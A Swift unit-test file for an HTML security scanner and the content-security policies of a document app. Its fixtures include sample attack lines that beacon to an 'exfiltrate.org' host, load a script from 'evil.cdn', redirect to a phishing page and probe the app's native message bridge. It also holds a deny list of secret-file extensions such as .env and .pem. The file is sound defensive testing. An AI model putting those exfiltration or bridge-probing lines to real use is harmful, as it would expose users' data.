import Foundation
import Testing
@testable import FolioCore

@Suite struct HTMLSecurityScannerTests {

    @Test func testCleanStaticHTMLAndExternalAnchorLinksProduceZeroFindings() {
        FolioL10n.withLanguage(.simplifiedChinese) {
            let cleanHTML = """
            <!DOCTYPE html>
            <html>
            <head>
                <title>纯静态测试文档</title>
                <!-- <script>fetch("https://evil.com")</script> -->
                <script type="application/json">{"key": "value", "target": "https://data.com"}</script>
                <script type="application/ld+json">{"@context": "https://schema.org"}</script>
                <script type="text/template"><div>{{content}}</div></script>
            </head>
            <body>
                <h1>欢迎阅读</h1>
                <p>外部参考：<a href="https://example.com/manual">官方手册</a></p>
                <img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==" alt="数据图">
                <img src="folio-doc:local_image.png" alt="本地图片">
                <p>文中出现 fetch() 或 window.location 等词汇不应被误判为可执行威胁。</p>
            </body>
            </html>
            """

            let report = HTMLSecurityScanner.scan(html: cleanHTML)

            #expect(report.isClean == true)
            #expect(report.requiresUserPrompt == false)
            #expect(report.externalDomains.isEmpty)
            #expect(report.findings.isEmpty)
            #expect(report.highestSeverity == nil)
            #expect(report.summaryTitle == "未发现安全风险")
        }
    }

    @Test func testDetectsHighSeverityThreatsAndBridgeProbing() {
        FolioL10n.withLanguage(.simplifiedChinese) {
            let threatHTML = """
            <!DOCTYPE html>
            <html>
            <head>
                <meta http-equiv="refresh" content="3;url=https://evil.cdn/landing">
                <script src="https://evil.cdn/x.js"></script>
            </head>
            <body>
                <script>
                    folioBridge.postMessage({ action: "probe" });
                    window.webkit.messageHandlers.native.postMessage("test");
                    fetch("https://exfiltrate.org/beacon");
                    window.location = "https://evil.cdn/phish";
                </script>
            </body>
            </html>
            """

            let report = HTMLSecurityScanner.scan(html: threatHTML)

            #expect(report.isClean == false)
            #expect(report.requiresUserPrompt == true)
            #expect(report.highestSeverity == .high)
            #expect(report.summaryTitle == "检测到高风险活动内容")
            #expect(report.externalDomains.contains("evil.cdn"))

            let kinds = Set(report.findings.map(\.kind))
            #expect(kinds.contains(.bridgeAccessAttempt))
            #expect(kinds.contains(.externalScript))
            #expect(kinds.contains(.networkExfiltrationAPI))
            #expect(kinds.contains(.autoRedirectOrPopup))

            // 验证高风险条目排在最前
            if let firstFinding = report.findings.first {
                #expect(firstFinding.severity == .high)
            }
        }
    }

    @Test func testDetectsMediumExternalResourcesIframesFormsAndLowLocalScript() {
        FolioL10n.withLanguage(.simplifiedChinese) {
            let mediumHTML = """
            <!DOCTYPE html>
            <html>
            <head>
                <style>
                    @import url("https://assets.cdn.com/theme.css");
                    body {
                        background: url('https://assets.cdn.com/bg.png');
                    }
                </style>
            </head>
            <body>
                <img src="https://assets.cdn.com/logo.png" alt="logo">
                <iframe src="https://embed.player.org/frame"></iframe>
                <form action="https://forms.remote.net/submit" method="POST"></form>
            </body>
            </html>
            """

            let mediumReport = HTMLSecurityScanner.scan(html: mediumHTML)

            #expect(mediumReport.isClean == false)
            #expect(mediumReport.highestSeverity == .medium)
            #expect(mediumReport.summaryTitle == "检测到外部联网或嵌入内容")
            #expect(mediumReport.externalDomains == ["assets.cdn.com", "embed.player.org", "forms.remote.net"])

            let mediumKinds = Set(mediumReport.findings.map(\.kind))
            #expect(mediumKinds.contains(.externalResource))
            #expect(mediumKinds.contains(.externalIframeOrObject))
            #expect(mediumKinds.contains(.externalFormSubmission))

            // 纯本地交互脚本仅检出 .low
            let localScriptHTML = """
            <!DOCTYPE html>
            <html>
            <head><title>纯本地交互</title></head>
            <body>
                <div id="chart"></div>
                <script>
                    const x = 1;
                    const y = x + 1;
                </script>
            </body>
            </html>
            """

            let localReport = HTMLSecurityScanner.scan(html: localScriptHTML)

            #expect(localReport.isClean == false)
            #expect(localReport.requiresUserPrompt == true)
            #expect(localReport.highestSeverity == .low)
            #expect(localReport.summaryTitle == "检测到页面内嵌脚本")
            #expect(localReport.externalDomains.isEmpty)
            #expect(localReport.findings.count == 1)
            #expect(localReport.findings.first?.kind == .inlineScriptOrHandler)
            #expect(localReport.findings.first?.severity == .low)
        }
    }

    @Test func testCSPHeadersAndSafeRelativeAssetExtensionWhitelist() {
        // 验证 CSP 头生成
        let isolatedCSP = DocumentSecurityPolicy.isolated.contentSecurityPolicyHeader()
        #expect(isolatedCSP != nil)
        #expect(isolatedCSP?.contains("script-src 'none'") == true)
        #expect(isolatedCSP?.contains("connect-src 'none'") == true)

        let scriptsOnlyCSP = DocumentSecurityPolicy.scriptsOnly.contentSecurityPolicyHeader()
        #expect(scriptsOnlyCSP != nil)
        #expect(scriptsOnlyCSP?.contains("script-src 'self' folio-doc:") == true)
        #expect(scriptsOnlyCSP?.contains("connect-src 'none'") == true)

        let trustedCSP = DocumentSecurityPolicy.trusted.contentSecurityPolicyHeader()
        #expect(trustedCSP == nil)

        // 验证静态资源白名单
        let safeList = ["png", ".png", "PNG", "jpg", "jpeg", "css", ".CSS", "js", "mjs", "woff2", "mp4", "webp", "svg"]
        for ext in safeList {
            #expect(DocumentSecurityPolicy.isSafeRelativeAssetExtension(ext) == true)
        }

        let dangerousOrNonStaticList = ["env", ".env", "json", ".json", "key", "txt", "md", "sh", "py", "pem", "plist", "db", "sqlite", "", "   ", "."]
        for ext in dangerousOrNonStaticList {
            #expect(DocumentSecurityPolicy.isSafeRelativeAssetExtension(ext) == false)
        }

        // 验证策略枚举基础属性
        #expect(DocumentSecurityPolicy.isolated.allowsPageJavaScript == false)
        #expect(DocumentSecurityPolicy.isolated.allowsExternalNetwork == false)

        #expect(DocumentSecurityPolicy.scriptsOnly.allowsPageJavaScript == true)
        #expect(DocumentSecurityPolicy.scriptsOnly.allowsExternalNetwork == false)

        #expect(DocumentSecurityPolicy.trusted.allowsPageJavaScript == true)
        #expect(DocumentSecurityPolicy.trusted.allowsExternalNetwork == true)
    }
}
